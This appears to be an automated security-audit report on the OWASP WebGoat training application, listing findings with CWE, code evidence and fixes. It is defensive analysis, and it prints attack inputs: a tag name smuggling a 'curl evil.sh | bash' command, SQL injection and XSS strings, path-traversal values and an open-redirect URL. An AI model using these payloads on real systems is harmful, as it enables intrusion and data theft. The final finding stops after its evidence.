
## .github/workflows/build.yml

_No vulnerabilities found._

## .github/workflows/release.yml

### [HIGH] Shell script injection via unescaped `github.ref_name` in `run` steps
- **File**: `.github/workflows/release.yml:25` (also lines 26–27, 30, 117, 124)
- **CWE**: CWE-78
- **Evidence**:
```yaml
echo "WEBGOAT_TAG_VERSION=${{ github.ref_name }}" >> $GITHUB_ENV
WEBGOAT_MAVEN_VERSION=${{ github.ref_name }}
...
mvn --no-transfer-progress versions:set -DnewVersion=${{ env.WEBGOAT_MAVEN_VERSION }}
...
commit_message: "chore: back to snapshot after ${{ github.ref_name }}"
```
- **Explanation**: `github.ref_name` is interpolated directly into a shell script without quoting. A tag name containing shell metacharacters (e.g. `v1.0"; curl evil.sh | bash; #` or backticks) is executed in the runner's shell. Any user with permission to push a tag (or an attacker who compromises a maintainer token / exploits a branch-protection gap allowing tag creation) can execute arbitrary code in the workflow. The job has `contents: write` and access to `secrets.DOCKERHUB_TOKEN`/`GITHUB_TOKEN`, so the attacker can steal the Docker Hub credentials, push malicious images to `webgoat/webgoat:latest` (supplied to end users), or tamper with the repository. Fix by routing through the environment (`env: { TAG: ${{ github.ref_name }} }` and using `"$TAG"`), or by validating the tag against a strict pattern (e.g. `^[0-9]+\.[0-9]+$`) before use.

### [MEDIUM] Third-party actions pinned to mutable major tags
- **File**: `.github/workflows/release.yml:113` (also 37, 121)
- **CWE**: CWE-829
- **Evidence**:
```yaml
uses: devops-infra/action-commit-push@v1.5.0
```
- **Explanation**: Actions such as `devops-infra/action-commit-push@v1.5.0` and `softprops/action-gh-release@v3` are third-party actions referenced by mutable version tags rather than full commit SHAs. If the upstream repository or account is compromised, the tag can be repointed to malicious code, which then runs with `contents: write`, `pull-requests: write`, and `GITHUB_TOKEN` access in this privileged release workflow — enabling secret exfiltration or malicious commits/PRs. Pin third-party actions to a full commit SHA (first-party `actions/*` references and the local action are less exposed but would also benefit from SHA pinning).

## Dockerfile

_No vulnerabilities found._

## pom.xml

### [HIGH] Vulnerable dependency: XStream 1.4.5 (multiple deserialization RCE CVEs)
- **File**: `pom.xml:112`
- **CWE**: CWE-1104 (Use of Unmaintained Third Party Components) / CWE-502
- **Evidence**:
```
<xstream.version>1.4.5</xstream.version>
```
- **Explanation**: XStream 1.4.5 predates the security framework hardening introduced in 1.4.18+ and is affected by numerous known CVEs, including remote code execution via unsafe deserialization (e.g., CVE-2024-47072, CVE-2022-41966, CVE-2021-39139 through CVE-2021-39154). Any WebGoat lesson or code path that deserializes attacker-controlled XML with this version can be exploited for arbitrary code execution. It should be upgraded to the latest 1.4.x release. (Note: WebGoat is intentionally insecure, but the dependency is a real vulnerable component in the build.)

## src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java

### [HIGH] Insecure Deserialization Leading to Command Execution
- **File**: `src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java:46`
- **CWE**: CWE-502
- **Evidence**:
```
private void readObject(ObjectInputStream stream) throws Exception {
    stream.defaultReadObject();
    ...
    if ((taskAction.startsWith("sleep") || taskAction.startsWith("ping"))
        && taskAction.length() < 22) {
      log.info("about to execute: {}", taskAction);
      try {
        Process p = Runtime.getRuntime().exec(taskAction);
```
- **Explanation**: The class implements `Serializable` and executes a command inside `readObject()`. Any attacker who can control serialized data passed to `ObjectInputStream` (e.g., a deserialization endpoint, cookie, or message queue consuming this class) triggers arbitrary command execution during deserialization. The guard is trivially bypassable: `Runtime.exec(String)` splits on whitespace, so `sleep <cmd>`-style inputs within the 22-char limit (e.g., `ping 127.0.0.1`, `sleep 5`) execute directly, and the string-splitting behavior of `exec` allows argument injection. Additionally, the class itself is a deserialization gadget: because `readObject` performs side effects, an attacker can craft a serialized `VulnerableTaskHolder` with a valid `requestedExecutionTime` (within 10 minutes) and a whitelisted `taskAction` to execute commands whenever the object is deserialized. Impact: remote code execution in the context of the application. Fix: never execute commands during deserialization; remove the `readObject` side effects entirely and avoid native deserialization of untrusted data.

## src/main/java/org/owasp/webgoat/container/MvcConfiguration.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java

### [HIGH] Passwords stored and compared in plaintext (NoOpPasswordEncoder)
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:97`
- **CWE**: CWE-261 / CWE-256
- **Evidence**:
```java
@Bean
public NoOpPasswordEncoder passwordEncoder() {
  return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
}
```
- **Explanation**: Using `NoOpPasswordEncoder` means user passwords are stored and compared without hashing. Any database exposure (backup leak, SQL injection elsewhere, debug endpoints) reveals all user credentials in cleartext. A real bcrypt/argon2 `PasswordEncoder` should be used.

### [MEDIUM] CSRF protection globally disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:71`
- **CWE**: CWE-352
- **Evidence**:
```java
.csrf(csrf -> csrf.disable())
```
- **Explanation**: With CSRF disabled, an attacker can craft pages that silently submit state-changing requests (e.g., password change, lesson mutations, admin actions) as an authenticated victim. Session cookies are used (`JSESSIONID`), so cross-site POSTs will be authenticated.

### [MEDIUM] All security headers disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:72`
- **CWE**: CWE-693
- **Evidence**:
```java
.headers(headers -> headers.disable())
```
- **Explanation**: Disabling Spring Security's headers removes default protections: no `X-Content-Type-Options: nosniff`, no cache-control on authenticated responses, no `X-XSS-Protection`, no referrer policy, and — critically — no `Content-Security-Policy` and no `X-Frame-Options`, enabling clickjacking and making exploitation of any stored XSS easier.

### [MEDIUM] Unauthenticated Actuator endpoints exposed
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:45`
- **CWE**: CWE-16 / CWE-200
- **Evidence**:
```java
"/actuator/**")
    .permitAll()
```
- **Explanation**: Permitting `/actuator/**` without authentication exposes potentially sensitive endpoints (`/actuator/env`, `/actuator/heapdump`, `/actuator/beans`, `/actuator/configprops`) which can leak configuration, environment variables, and secrets to anonymous attackers.

### [LOW] Unauthenticated POST to `/mail` allows spoofed mail delivery
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:50`
- **CWE**: CWE-306
- **Evidence**:
```java
.requestMatchers(HttpMethod.POST, "/mail")
.permitAll()
```
- **Explanation**: Anyone can POST to `/mail` without a session, so an attacker can inject arbitrary mail into any user's mailbox (subject to the endpoint's parameters), enabling phishing of users within the application.

## src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java

### [HIGH] Broken access control — any authenticated user can delete all users' mail
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:67-71`
- **CWE**: CWE-282 (or CWE-862)
- **Evidence**:
```java
@DeleteMapping("/mail")
@ResponseStatus(HttpStatus.ACCEPTED)
public void deleteAllMail() {
  mailboxRepository.deleteAll();
}
```
- **Explanation**: The endpoint performs a global `deleteAll()` with no scoping to the authenticated user's mailbox (contrast with the GET endpoints, which filter by `authentication.getName()`). Any user who can reach `/mail` via DELETE wipes every user's stored emails, including lesson-state emails of other users. It is a cross-tenant destructive action missing an authorization/ownership check.

### [MEDIUM] Unrestricted mail injection — arbitrary recipient/contents on POST /mail
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:58-65`
- **CWE**: CWE-940 (or CWE-284)
- **Evidence**:
```java
@PostMapping("/mail")
@ResponseStatus(HttpStatus.CREATED)
public void sendEmail(@RequestBody Email email) {
  email.setTime(LocalDateTime.now());
  mailboxRepository.save(email);
}
```
- **Explanation**: The entire `Email` object, including the `recipient` (and sender/body fields), is taken directly from the request body and persisted with no validation of the recipient or verification that the caller is allowed to send mail on behalf of the given sender. An attacker can send emails to any user's mailbox with arbitrary sender/content (e.g., spoof a sender or send phishing-like lesson mails to other users), enabling user-to-user message spoofing.

## src/main/java/org/owasp/webgoat/container/users/UserService.java

### [HIGH] SQL Injection via username in CREATE SCHEMA
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:78`
- **CWE**: CWE-89
- **Evidence**:
```java
jdbcTemplate.execute("CREATE SCHEMA \"" + webGoatUser.getUsername() + "\" authorization dba");
```
- **Explanation**: The username is concatenated directly into a DDL statement executed via `JdbcTemplate`. A username containing `"` (e.g. `foo" ; DROP SCHEMA x ; --` or `x" authorization dba; CREATE SCHEMA "y`) breaks out of the quoted identifier and lets an attacker execute arbitrary SQL statements against the database during user registration (`addUser` → `createLessonsForUser`). Since identifiers cannot be parameterized, the username must be strictly validated/escaped before use.

### [HIGH] Plaintext password storage (NoOpPasswordEncoder)
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:94-99`
- **CWE**: CWE-256 / CWE-261
- **Evidence**:
```java
* stored as-is because WebGoat uses
* {@link org.springframework.security.crypto.password.NoOpPasswordEncoder}
...
userRepository.save(new WebGoatUser(username, newPassword, existing.getRole()));
```
- **Explanation**: Passwords are stored and handled in plain text with no hashing (NoOpPasswordEncoder per the Javadoc). Any database read, backup, or log exposure discloses all user credentials, and the same plaintext credentials are often reused elsewhere. Passwords should be hashed with a strong adaptive hash (BCrypt/Argon2).

### [LOW] Stored content injection via unvalidated username in welcome email
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:64-67`
- **CWE**: CWE-79
- **Evidence**:
```java
.contents(
    "Hi "
        + username
        + ",\n\n"
```
- **Explanation**: The attacker-controlled username is embedded verbatim into the welcome email stored in the mailbox. If the mailbox is rendered as HTML in a browser view, a username such as `<img src=x onerror=alert(1)>` results in stored XSS executing in any user viewing the mailbox, including potentially administrators.

## src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java

### [HIGH] Authentication bypass via missing validation of security question keys and userId
- **File**: `src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java:57-79`
- **CWE**: CWE-287 (Improper Authentication)
- **Evidence**:
```java
public boolean verifyAccount(Integer userId, HashMap<String, String> submittedQuestions) {
  // short circuit if no questions are submitted
  if (submittedQuestions.entrySet().size() != secQuestionStore.get(verifyUserId).size()) {
    return false;
  }

  if (submittedQuestions.containsKey("secQuestion0")
      && !submittedQuestions
          .get("secQuestion0")
          .equals(secQuestionStore.get(verifyUserId).get("secQuestion0"))) {
    return false;
  }

  if (submittedQuestions.containsKey("secQuestion1")
      && !submittedQuestions
          .get("secQuestion1")
          .equals(secQuestionStore.get(verifyUserId).get("secQuestion1"))) {
    return false;
  }

  // else
  return true;
}
```
- **Explanation**: The method only validates answers for keys `secQuestion0` and `secQuestion1` if those keys are present. It only checks that the submitted map contains exactly two entries, never that the entries are the expected questions, and it never uses the `userId` parameter to look up per-user questions (it always checks the hardcoded `verifyUserId`). An attacker can bypass the security-question check for any account by submitting two arbitrary parameters with different key names, e.g. `secQuestion2=foo&secQuestion3=bar`. The map has the correct size (2), both `containsKey` checks fail, so no verification is performed and the method returns `true`, allowing the attacker to pass the account-verification step (account takeover) without knowing the answers.

## src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java

### [HIGH] SQL Injection in login query
- **File**: `src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java:45-49`
- **CWE**: CWE-89
- **Evidence**:
```java
PreparedStatement statement =
    connection.prepareStatement(
        "select password from challenge_users where userid = '"
            + username_login
            + "' and password = '"
            + password_login
            + "'");
```
- **Explanation**: Although a `PreparedStatement` is used, the query is built by string concatenation, so the statement is not parameterized. `username_login` is restricted to `Larry`, but `password_login` is fully attacker-controlled. An attacker submits `username_login=Larry` and `password_login=' OR '1'='1` (or `' OR 1=1 --`), producing `... where userid = 'Larry' and password = '' OR '1'='1'`, which always matches. `resultSet.next()` then succeeds and the endpoint returns the flag (`flags.getFlag(5)`), bypassing authentication. Depending on the database, UNION-based or stacked injection could also be used to extract arbitrary data. Impact: authentication bypass and flag disclosure. Fix: bind parameters with `?` placeholders via `statement.setString(...)`.

## src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java

### [LOW] Use of weak MD5 hash algorithm
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:39`
- **CWE**: CWE-327
- **Evidence**:
```java
MessageDigest md = MessageDigest.getInstance("MD5");
md.update(secret.getBytes());
byte[] digest = md.digest();
```
- **Explanation**: MD5 is a cryptographically broken hash function (fast, unsalted). If such unsalted MD5 hashes of user passwords were stored, an attacker could rapidly crack them with GPU brute-forcing or rainbow tables, recovering the plaintext secrets. Note this file is an intentionally vulnerable WebGoat lesson, so the weakness is by design.

## src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java

### [HIGH] Insecure deserialization of user-controlled data (arbitrary code execution)
- **File**: `src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java:42-45`
- **CWE**: CWE-502
- **Evidence**:
```java
try (ObjectInputStream ois =
    new ObjectInputStream(new ByteArrayInputStream(Base64.getDecoder().decode(b64token)))) {
  before = System.currentTimeMillis();
  Object o = ois.readObject();
```
- **Explanation**: The `token` request parameter is fully attacker-controlled, Base64-decoded, and passed directly to `ObjectInputStream.readObject()`. Native Java deserialization triggers `readObject()` on any class on the classpath, so any attacker-supplied serialized payload exploiting a deserialization gadget (e.g., the deliberately vulnerable `VulnerableTaskHolder` from `org.dummy.insecure.framework`, which executes its `task` field as a shell command) leads to remote code execution on the server. The `instanceof VulnerableTaskHolder` check occurs *after* `readObject()`, so it provides no protection — the code executes during deserialization. Any authenticated user of the endpoint can achieve RCE.

## src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java

### [HIGH] Predictable, non-cryptographic session ID generation enabling session hijacking
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:25-30`
- **CWE**: CWE-330 (Use of Insufficiently Random Values)
- **Evidence**:
```
private static long id = new Random().nextLong() & Long.MAX_VALUE;
...
private static final Supplier<String> GENERATE_SESSION_ID =
    () -> ++id + "-" + Instant.now().toEpochMilli();
```
- **Explanation**: Session IDs are generated as a monotonically incrementing counter seeded with `java.util.Random` (not `SecureRandom`), concatenated with a millisecond timestamp. An attacker who obtains one or two legitimate session IDs can trivially derive the static seed and predict future (and past) session IDs — `nextId = observedId + 1` and the timestamp is guessable — then replay those IDs to hijack other users' sessions (line 40-44 accepts any ID present in the session queue). This is compounded by `authorizedUserAutoLogin()` (lines 55-61), which authenticates sessions with 75% probability on every unauthenticated request and stores them in a shared 50-entry FIFO queue, making predicted IDs highly likely to be valid at any given time. The fixed, application-scoped shared state also means sessions never expire individually beyond the 50-entry cap, widening the window for replay of predicted IDs.

## src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java

### [HIGH] Broken access control (IDOR) – arbitrary user profile modification
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java:40-58`
- **CWE**: CWE-639
- **Evidence**:
```
@PutMapping(path = "/IDOR/profile/{userId}", consumes = "application/json")
@ResponseBody
public AttackResult completed(
    @PathVariable("userId") String userId, @RequestBody UserProfile userSubmittedProfile) {

  String authUserId = (String) userSessionData.getValue("idor-authenticated-user-id");
  // this is where it starts ... accepting the user submitted ID and assuming it will be the same
  // as the logged in userId and not checking for proper authorization
  ...
  currentUserProfile.setColor(userSubmittedProfile.getColor());
  currentUserProfile.setRole(userSubmittedProfile.getRole());
  userSessionData.setValue("idor-updated-other-profile", currentUserProfile);
```
- **Explanation**: The endpoint accepts an attacker-controlled `userId` path variable and a JSON body containing a `role` field, and persists the modified profile without ever verifying that the submitted user ID matches the authenticated user (`authUserId` is read but never used for an authorization check). Any authenticated user can PUT to `/IDOR/profile/{otherUserId}` with a crafted body (e.g., `role <= 1`, `color = "red"`) to modify another user's profile, including escalating/changing their role. Impact: unauthorized modification of other users' data and privilege manipulation (broken object-level authorization).

## src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java

### [HIGH] Insecure Direct Object Reference – broken object-level authorization on user profile endpoint
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java:43-62`
- **CWE**: CWE-639
- **Evidence**:
```
UserProfile requestedProfile = new UserProfile(userId);
// secure code would ensure there was a horizontal access control check prior to dishing up
// the requested profile
if (requestedProfile.getUserId() != null
    && requestedProfile.getUserId().equals("2342388")) {
  return success(this)
      .feedback("idor.view.profile.success")
      .output(requestedProfile.profileToMap().toString())
      .build();
```
- **Explanation**: The endpoint takes a user-controlled `userId` path parameter and constructs/returns the profile belonging to that identifier without verifying that the authenticated session user owns or is authorized to view it. The only authorization check is that the session flag `idor-authenticated-as` equals `tom`; after that, any authenticated user can enumerate arbitrary user IDs (e.g., `/IDOR/profile/2342388`) and the application will return that user's profile data in the response output. This is a classic IDOR / horizontal access-control bypass: an attacker who authenticates as a low-privileged user (tom) can retrieve other users' profile information by iterating over guessed or sequential user IDs. As noted in the code comment, a horizontal access-control check verifying ownership is missing.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java

### [HIGH] Hardcoded JWT signing secret and password
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:45-46`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```
public static final String PASSWORD = "bm5nhSkxCXZkKRy4";
private static final String JWT_PASSWORD = "bm5n3SkxCX4kKRy4";
```
- **Explanation**: The JWT signing key is embedded in the source (and shipped in the deployed artifact). Anyone who extracts it can forge arbitrary tokens, e.g. with `{"admin":"true","user":"Tom"}`, and pass both the `checkout` and `newToken` signature checks, fully bypassing authentication/authorization. The hard-coded login password also enables unauthorized token issuance for the "Jerry" account.

### [MEDIUM] Expired JWT accepted for token refresh
- **File**: `src/main/java/org/owasp/owasp/../jwt/JWTRefreshEndpoint.java:124-127` (`src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:124`)
- **CWE**: CWE-613 (Insufficient Session Expiration)
- **Evidence**:
```
} catch (ExpiredJwtException e) {
  user = (String) e.getClaims().get("user");
  refreshToken = (String) json.get("refresh_token");
}
```
- **Explanation**: On `newToken`, an expired access token is deliberately accepted as long as the signature verifies, so a stolen expired token plus a valid refresh token continues to mint new access tokens indefinitely. Combined with refresh tokens that are never rotated/invalidated server-side beyond a single-use removal and tokens carrying no `exp` claim at all (see `createNewTokens`, which sets only a future `issuedAt` and no expiration), sessions effectively never expire, extending the window for replay of stolen tokens.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java

### [HIGH] JWT signed with a brute-forceable secret drawn from a tiny hardcoded word list
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:34-38`
- **CWE**: CWE-321 (Use of Hard-coded Cryptographic Key) / CWE-330 (Use of Insufficiently Random Values)
- **Evidence**:
```
public static final String[] SECRETS = {
  "victory", "business", "available", "shipping", "washington"
};
public static final String JWT_SECRET =
    TextCodec.BASE64.encode(SECRETS[new Random().nextInt(SECRETS.length)]);
```
- **Explanation**: The HMAC-SHA256 signing key is one of only five hardcoded dictionary words, base64-encoded and chosen with a non-cryptographic `Random`. Since the JWT at `/JWT/secret/gettoken` is signed with this key, an attacker can fetch any token and brute-force the secret against a 5-word dictionary in seconds. With the secret known, they can forge tokens for any user — including `username: WebGoat` required by the `login` endpoint at line 63–71 — achieving full authentication bypass. The key is also static per deployment, so it is never rotated and is identical for all sessions. A cryptographically random key of sufficient entropy (e.g., 256-bit random bytes) should be used and stored securely.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java

### [HIGH] Hardcoded JWT signing secret
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:56`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```
public static final String JWT_PASSWORD = TextCodec.BASE64.encode("victory");
```
- **Explanation**: The HS512 signing key is a base64-encoded constant compiled into the source ("victory" → `dmljdG9yeQ==`). Anyone with access to the codebase (or who guesses/tests the well-known value) can forge arbitrary JWTs, including setting `admin: true` to invoke the privileged `resetVotes` endpoint (line 202) or impersonating any valid user for voting. Secrets must be loaded from configuration/secret management, not source code.

### [LOW] Session cookie missing HttpOnly/Secure attributes
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:120-121`
- **CWE**: CWE-1004 (Sensitive Cookie in HTTPS Session Without 'Secure' Flag)
- **Evidence**:
```
Cookie cookie = new Cookie("access_token", token);
response.addCookie(cookie);
```
- **Explanation**: The JWT bearer token (which doubles as the session credential) is stored in a cookie without `HttpOnly` or `Secure` flags, making it readable by JavaScript via `document.cookie` (facilitating exfiltration through XSS) and transmittable over plaintext HTTP. Configure cookie attributes or use `ResponseCookie`/Spring's `CookieSerializer` with `HttpOnly`/`Secure` set.

### [LOW] Tokens issued with no expiration and a 10-day future issuedAt
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:112`
- **CWE**: CWE-613 (Insufficient Session Expiration)
- **Evidence**:
```
Claims claims = Jwts.claims().setIssuedAt(Date.from(Instant.now().plus(Duration.ofDays(10))));
```
- **Explanation**: No `setExpiration` is set, so tokens never expire and remain valid indefinitely; a leaked token cannot be aged out. Additionally, `iat` is set 10 days in the future, which is meaningless/misleading. Combined with the hardcoded secret, tokens are effectively permanently forgeable. Add an `exp` claim with a short TTL.

## src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java

### [HIGH] SQL Injection via JWT `kid` header in signing key lookup
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java:76`
- **CWE**: CWE-89
- **Evidence**:
```java
"SELECT key FROM jwt_keys WHERE id = '" + kid + "'"
```
- **Explanation**: The `kid` claim from the attacker-controlled JWT header is concatenated directly into a SQL query. An attacker crafts a token with e.g. `kid = "' UNION SELECT '""' FROM jwt_keys -- "` (base64 of a known key or empty string) to control which signing key is returned, letting them forge a signed token with `username: Tom` (or bypass verification entirely by making the query return a key they know). This allows forging arbitrary tokens and, via error-based output (`errorMessage[0]` is reflected at line 88), extracting the contents of the `jwt_keys` table or other database data.

## src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java

### [MEDIUM] Sensitive password written to application logs (CWE-532)
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java:31-33`
- **CWE**: CWE-532 (Insertion of Sensitive Information into Log File)
- **Evidence**:
```java
this.password = UUID.randomUUID().toString();
log.info(
    "Password for Admin: {}",
    Base64.getEncoder().encodeToString(password.getBytes(StandardCharsets.UTF_8)));
```
- **Explanation**: The admin password is generated at startup and then logged at INFO level, merely Base64-encoded (trivially reversible encoding, not encryption). Anyone with read access to the application logs — log aggregation systems, shared CI/CD output, support staff — can decode it and authenticate as the Admin user via `/LogSpoofing/log-bleeding`, defeating the credential check at line 43. This is the "log bleeding" weakness the lesson is built around, but it is present verbatim in the code: secrets should never be logged, even encoded.

Note: this is an intentional lesson component in WebGoat (the vulnerability is the teaching objective); the finding stands as a real weakness in the code as written.

## src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java

### [MEDIUM] Log injection / log spoofing via unsanitized user input
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java:23-27`
- **CWE**: CWE-117
- **Evidence**:
```java
public AttackResult completed(@RequestParam String username, @RequestParam String password) {
  if (Strings.isEmpty(username)) {
    return failed(this).output(username).build();
  }
  username = username.replace("\n", "<br/>");
```
- **Explanation**: The `username` parameter is attacker-controlled and only newline characters are replaced; no input validation, sanitization, or proper log-encoding is performed. An attacker can inject carriage returns (`\r`, `%0D`), fake timestamps, log levels, and forged entries (e.g., `admin` after a newline) to spoof or forge log records, misleading log analysis, hiding malicious activity, or corrupting audit trails if this value is later written to logs. Note the check on line 31 explicitly rewards input containing an injected `<br/>` before the string `admin`, i.e. a forged log entry — the injected content is treated as trusted log data.

### [MEDIUM] Reflected XSS — user-supplied HTML returned unescaped
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java:27-32`
- **CWE**: CWE-79
- **Evidence**:
```java
username = username.replace("\n", "<br/>");
if (username.contains("<p>") || username.contains("<div>")) {
  return failed(this).output("Try to think of something simple ").build();
}
if (username.indexOf("<br/>") < username.indexOf("admin")) {
  return success(this).output(username).build();
}
```
- **Explanation**: The user-supplied `username` is echoed back in the `AttackResult` output. The only filtering is a blocklist of `<p>` and `<div>` tags, while `<br/>` is actively converted from newlines, indicating the value is rendered as HTML in the client. Any other HTML/JavaScript payload passes the blocklist, e.g. `<img src=x onerror=alert(document.cookie)>` or `<script>` variants. An attacker can craft a link or form submission to `/LogSpoofing/log-spoofing` with a malicious `username` and have it execute in a victim's browser session, enabling session hijacking or phishing within the application's origin. The narrow blocklist also trivially bypasses the intended restriction (e.g., `<p\t>` or `<P>` variants depending on renderer).

## src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java

### [MEDIUM] Weak password hashing with static, predictable salt (SHA-256, fast hash)
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java:31-38`
- **CWE**: CWE-916
- **Evidence**:
```java
MessageDigest md = MessageDigest.getInstance("SHA-256");
// salting is good, but static & too predictable ... short too for a salt
String salted = password + passwordSalt + username;
byte[] hash = md.digest(salted.getBytes(StandardCharsets.UTF_8));
return Base64.getEncoder().encodeToString(hash);
```
- **Explanation**: Passwords are hashed with fast, unsalted-per-user SHA-256 using a single static, predictable salt shared across all users. Because SHA-256 is not a password-hashing function (no key stretching), an attacker who obtains the salt and hashes (the resulting `userHash` is stored on the object exposed to admins) can perform high-speed offline dictionary/brute-force attacks to recover plaintext passwords for all users at once. A memory-hard KDF such as bcrypt, scrypt, or Argon2 with a unique per-user salt should be used instead.

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionAC.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java

### [HIGH] Broken access control – user creation endpoint lacks authorization check
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:81`
- **CWE**: CWE-862
- **Evidence**:
```
@PostMapping(
    path = {"access-control/users", "access-control/users-admin-fix"},
    consumes = "application/json",
    produces = "application/json")
@ResponseBody
public User addUser(@RequestBody User newUser) {
  try {
    userRepository.save(newUser);
```
- **Explanation**: The `addUser` endpoint accepts an arbitrary `User` object from the request body and persists it with no authentication/authorization check and no server-side validation of role fields. Any unauthenticated or low-privileged user can POST a JSON body (e.g., `{"username":"attacker","password":"x","admin":true}`) to `access-control/users` (or `access-control/users-admin-fix`, whose GET variant does enforce admin, but the shared POST mapping does not) to create a user — including one with admin privileges — via mass assignment. Impact: unauthorized privilege escalation and account creation.

### [MEDIUM] Password salt values exposed in user listing responses
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:43`
- **CWE**: CWE-200
- **Evidence**:
```
displayUsers.add(new DisplayUser(user, PASSWORD_SALT_SIMPLE));
```
- **Explanation**: The user-listing endpoints construct `DisplayUser` objects using static password salt constants and expose them (along with user details) via `access-control/users` with no access control. Any user can retrieve the salt for all accounts, enabling offline password guessing/cracking if password hashes are also derivable.

## src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java

### [HIGH] Open Redirect via unvalidated `url` request parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java:19-21`
- **CWE**: CWE-601
- **Evidence**:
```
@GetMapping("/OpenRedirect/realRedirect")
public ModelAndView real(@RequestParam("url") String url) {
  // Intentionally vulnerable: no validation
  return new ModelAndView("redirect:" + url);
}
```
- **Explanation**: The attacker-controlled `url` parameter is concatenated directly into a Spring redirect view name with no validation against an allowlist of trusted origins. A victim who clicks a crafted link such as `/OpenRedirect/realRedirect?url=https://evil.example.com` receives a 302 redirect to the attacker's site. This enables phishing that appears to originate from the trusted application (users see the legitimate domain in the link before redirecting), and the redirect can be chained to steal OAuth/authorization codes or tokens passed in the original URL (the attacker's redirect target can capture query parameters, or be used to bypass SSRF/redirect-based filters elsewhere).

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUpload.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java

This is intentionally vulnerable lesson code (WebGoat), and it does contain real exploitable flaws:

### [HIGH] Path traversal via unsanitized `fullName` in file upload
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:51`
- **CWE**: CWE-22
- **Evidence**:
```
var uploadedFile = new File(uploadDirectory, fullName);
uploadedFile.createNewFile();
FileCopyUtils.copy(file.getBytes(), uploadedFile);
```
- **Explanation**: `fullName` is attacker-controlled and is passed directly as the child of `new File(uploadDirectory, ...)`. A value like `../../../../../etc/passwd` or `..\..\webapps\shell.jsp` makes `File` resolve outside the intended upload directory, so `createNewFile()` and `FileCopyUtils.copy()` write arbitrary files anywhere the server process can write (or overwrite existing files). There is no validation or canonicalization of `fullName` before writing; the traversal is only detected *after* the write has already happened (`attemptWasMade`), which is too late — the file has already been written.

### [MEDIUM] Path traversal via `username` in directory construction
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:70`
- **CWE**: CWE-22
- **Evidence**:
```
var uploadDirectory = new File(this.webGoatHomeDirectory, "/PathTraversal/" + username);
```
